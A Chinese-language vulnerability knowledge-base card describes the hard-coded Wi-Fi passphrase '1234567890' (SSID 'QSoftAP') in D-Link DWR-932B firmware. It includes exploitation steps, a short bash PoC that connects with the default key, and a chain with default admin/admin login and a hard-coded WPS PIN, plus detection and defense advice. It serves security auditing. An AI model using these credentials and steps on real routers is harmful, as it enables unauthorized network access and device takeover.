---
id: iot-dlink-dwr932b-default-wifi-psk-1234567890-qsoftap
title: D-Link DWR-932B 固件 hostapd/wpa_supplicant 配置硬编码默认 Wi-Fi 口令 1234567890（SSID QSoftAP）
type: scenario
domain: iot
path: iot
technique: dlink-dwr932b-hardcoded-wifi-psk-qsoftap
tags:
- iot
- router
- dlink
- wifi
- wpa-psk
- hardcoded-secret
- firmware
- credential
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1044
  verified_at: '2026-12-10T14:43:46+08:00'
  notes: 已对照原文与图3图4核对；wpa_passphrase 1234567890与QSoftAP配置一致；静态配置证据
url: /docs/iot/iot-dlink-dwr932b-default-wifi-psk-1234567890-qsoftap/
draft: false
kb_aliases:
- DWR-932B Wi-Fi 默认密码
- QSoftAP 默认口令
- wpa_passphrase 1234567890
- hostapd 配置硬编码 PSK
---

## 一句话结论

D-Link DWR-932B 固件内多个无线配置文件把设备自身 AP 的 WPA-PSK 写死为 `1234567890`（SSID 为 `QSoftAP`/`QSoftAP1` 等）：攻击者在无线覆盖范围内可直接用该口令连接设备默认 Wi-Fi，进入设备内网，再结合设备管理面的默认凭证即可进一步控制路由器。

## 原理

- **配置中的明文 PSK**：固件 rootfs 中 `etc/wpa_supplicant.conf` 含 `psk="1234567890"`，`etc/AR6003_AP1_hostapd.conf`、`etc/AR6004_AP1_hostapd.conf`、`etc/AR6004_hostapd.conf`、`etc/AR6003_hostapd.conf` 均含 `wpa_passphrase=1234567890`，对应 `ssid="QSoftAP"` 类默认 SSID。hostapd 直接用该字符串做 AP 的四次握手密钥，不需要先登录管理界面。
- **为什么危害直接**：WPA2-PSK 的安全性完全取决于 PSK 的保密性；密钥在固件中固定且所有同型号设备相同，等于全网同口令。攻击者只要拿到任意一台设备的固件（官网可下载）或直接猜默认值，就能接入任意默认配置设备的 WLAN。
- **信息收集方法**：解包固件后 `grep -r "wpa_passphrase\|psk="` 即可批量提取所有无线配置；同型号设备默认配置相同，凭据可复用。
- **边界**：用户修改过 Wi-Fi 口令的设备不受影响；若设备默认使用 WPS/无密码开放网络，则本卡不适用。原文只做静态配置审计，未实测连接。

## 触发条件

- 目标设备保留出厂默认无线配置（SSID 为 QSoftAP 系列、未改 Wi-Fi 口令）。
- 攻击者在无线覆盖范围内。
- 设备 AP 处于开启状态。

## 利用步骤

1. 固件提取：解包 rootfs，`grep -rn "wpa_passphrase" etc/`、`grep -rn "psk=" etc/wpa_supplicant.conf`，得到默认 SSID 与 PSK。
2. 无线扫描：`iwlist <iface> scan` 或 `airodump-ng`，寻找 SSID 为 `QSoftAP`/`QSoftAP1` 的 AP。
3. 连接：`wpa_supplicant` 或 `nmcli` 使用 PSK `1234567890` 连接目标 AP。
4. 进入内网后访问路由器管理面（如 192.168.1.1），尝试默认管理员 `admin/admin`；若成功即获得设备控制权。
5. 记录连接与访问证据；授权测试后断开并恢复。

## PoC

```bash
# 1) 从固件 rootfs 提取默认口令
grep -rn "wpa_passphrase\|psk=" etc/ | head

# 2) 生成连接配置
cat > qsoftap.conf <<'EOF'
network={
    ssid="QSoftAP"
    psk="1234567890"
}
EOF
wpa_supplicant -i wlan0 -c qsoftap.conf -B
dhclient wlan0
```

## 变体与关联

- 与硬编码 WPS PIN `28296607` 互补：一个直接读配置拿 PSK，一个走 WPS 协议换 PSK。
- 与默认管理员 `admin/admin` 组合成完整链路：接入 Wi-Fi → 登录管理面 → 修改配置/升级固件。
- 变体：同类问题常见于运营商定制 CPE 与 OEM 路由器；审计时同时检查 `hostapd.conf`、`wpa_supplicant.conf`、`/etc/config/wireless`、nvram 中的 `wl0_wpa_psk` 等键。

## 检测与防御

- 检测：固件中存在 `wpa_passphrase`/`psk` 明文常量；多台同型号设备使用相同 BSSID 前缀与相同 PSK（可通过无线侧关联行为辅助判断）。
- 防御：出厂为每台设备生成唯一随机 PSK 并随机化 SSID 后缀；首次登录强制修改 Wi-Fi 口令；升级固件避免配置写死。
